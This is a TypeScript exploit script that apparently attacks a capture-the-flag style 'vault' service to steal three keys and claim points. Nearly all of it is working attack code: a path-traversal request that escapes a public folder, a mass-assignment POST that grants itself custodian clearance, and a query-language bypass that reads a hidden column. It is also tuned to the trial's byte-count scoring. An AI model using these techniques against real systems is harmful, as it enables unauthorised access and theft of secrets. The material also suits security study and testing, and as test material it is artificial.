// Take the first three keys from the Tendrelo vault.
//
// The vault's source ships with the bounty, so each tier's path is a rule read off that source rather than a guess:
//
//   tier 1  GET /v1/files normalises the name it is given after joining it to /srv/vault/, so "public/../keys/tier-01.wif"
//           passes the startsWith("public/") test and then walks out of public/ into the vault's own key folder.
//   tier 2  POST /v1/account copies every non-reserved field of its body onto the account object, so it takes a
//           "clearance" the route never meant to accept; with clearance "custodian" GET /v1/custody/sealed hands over
//           the custody key.
//   tier 3  POST /v1/query only validates show's first column, then fills every column it was asked for, so
//           "show plan,_sealed" returns the _sealed column the table keeps hidden from the query language.
//
// The trial ranks on points first and wire bytes second, and once the keys are taken the points cannot differ, so the
// kit is written to the byte floor: one request per discovery and one per claim (seven in all), every request target
// as short as the vault's own parser allows, and each key presented as the WIF the vault just gave us, which is twelve
// bytes shorter than its 64 hex characters. The trial's wire counter charges a flat 64 bytes a request for the line and
// headers, so nothing here tries to trim those.
//
// Determinism: requests go out one at a time in a fixed order, nothing reads a clock and nothing is random, so a replay
// makes the same requests and leaves the same state. No model call is made.

import { readFileSync } from 'node:fs';
import { Agent, request } from 'node:http';

const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');
const origin = new URL(base);

// The brief is the task's own data; read it so a trial without one fails here, before a request is spent.
try {
  const brief = process.env.MAKEFUN_PROMPT_FILE;
  if (brief) readFileSync(brief, 'utf8');
} catch {
  // A missing brief changes nothing: the routes below are known from the vault's source, which is public in the kit.
}

type Answer = { status: number; body: any };

const agent = new Agent({ keepAlive: true, maxSockets: 1 });

function call(method: 'GET' | 'POST', target: string, body?: string): Promise<Answer> {
  return new Promise((resolve, reject) => {
    const payload = body === undefined ? null : Buffer.from(body, 'utf8');
    const req = request(
      {
        host: origin.hostname,
        port: origin.port || 80,
        method,
        path: target,
        agent,
        headers: payload === null
          ? { connection: 'keep-alive' }
          : { 'content-type': 'application/json', 'content-length': payload.length, connection: 'keep-alive' },
      },
      (res) => {
        const chunks: Buffer[] = [];
        res.on('data', (c: Buffer) => chunks.push(c));
        res.on('end', () => {
          const text = Buffer.concat(chunks).toString('utf8');
          let parsed: any = null;
          try {
            parsed = text.length === 0 ? null : JSON.parse(text);
          } catch {
            parsed = null;
          }
          resolve({ status: res.statusCode ?? 0, body: parsed });
        });
        res.on('error', reject);
      },
    );
    req.on('error', reject);
    if (payload !== null) req.write(payload);
    req.end();
  });
}

/** A key as the vault will take it back: the WIF it just showed, trimmed of the trailing newline it appends. */
function keyText(v: unknown): string | null {
  if (typeof v !== 'string') return null;
  const t = v.trim();
  return t.length > 0 ? t : null;
}

async function discover(): Promise<{ tier: number; key: string }[]> {
  const found: { tier: number; key: string }[] = [];

  // Tier 1: out of public/ and into the key folder, in one GET.
  try {
    const a = await call('GET', '/v1/files?name=public/../keys/tier-01.wif');
    const key = a.status === 200 ? keyText(a.body?.text) : null;
    if (key !== null) found.push({ tier: 1, key });
    else process.stdout.write(`tier 1: ${a.status} ${JSON.stringify(a.body?.error ?? '')}\n`);
  } catch (err) {
    process.stdout.write(`tier 1: ${(err as Error).message}\n`);
  }

  // Tier 2: give ourselves custodian clearance, then read the sealed custody file.
  try {
    const set = await call('POST', '/v1/account', '{"display_name":"a","clearance":"custodian"}');
    if (set.status === 200 && set.body?.account?.clearance === 'custodian') {
      const a = await call('GET', '/v1/custody/sealed');
      const key = a.status === 200 ? keyText(a.body?.sealed?.wif) : null;
      if (key !== null) found.push({ tier: 2, key });
      else process.stdout.write(`tier 2: ${a.status} ${JSON.stringify(a.body?.error ?? '')}\n`);
    } else {
      process.stdout.write(`tier 2: clearance refused ${set.status} ${JSON.stringify(set.body?.error ?? '')}\n`);
    }
  } catch (err) {
    process.stdout.write(`tier 2: ${(err as Error).message}\n`);
  }

  // Tier 3: the query checks only show's first column, so ask for the hidden one after a visible one.
  try {
    const q = 'find accounts where plan="custody"show plan,_sealed';
    const a = await call('POST', '/v1/query', JSON.stringify({ q }));
    const key = a.status === 200 ? keyText(a.body?.rows?.[0]?._sealed) : null;
    if (key !== null) found.push({ tier: 3, key });
    else process.stdout.write(`tier 3: ${a.status} ${JSON.stringify(a.body?.error ?? '')}\n`);
  } catch (err) {
    process.stdout.write(`tier 3: ${(err as Error).message}\n`);
  }

  return found;
}

async function claim(tier: number, key: string): Promise<void> {
  const a = await call('POST', '/v1/claim', JSON.stringify({ tier, key }));
  if (a.status !== 200) throw new Error(`${a.status} ${JSON.stringify(a.body?.error ?? '')}`);
  if (a.body?.correct !== true) throw new Error('the vault says the key is wrong');
  process.stdout.write(`tier ${tier}: claimed${a.body?.first === true ? ' (first)' : ''}\n`);
}

const keys = await discover();
for (const k of keys) {
  try {
    await claim(k.tier, k.key);
  } catch (err) {
    process.stdout.write(`tier ${k.tier}: claim failed: ${(err as Error).message}\n`);
  }
}

agent.destroy();
process.stdout.write(`${keys.length} of 3 keys taken\n`);
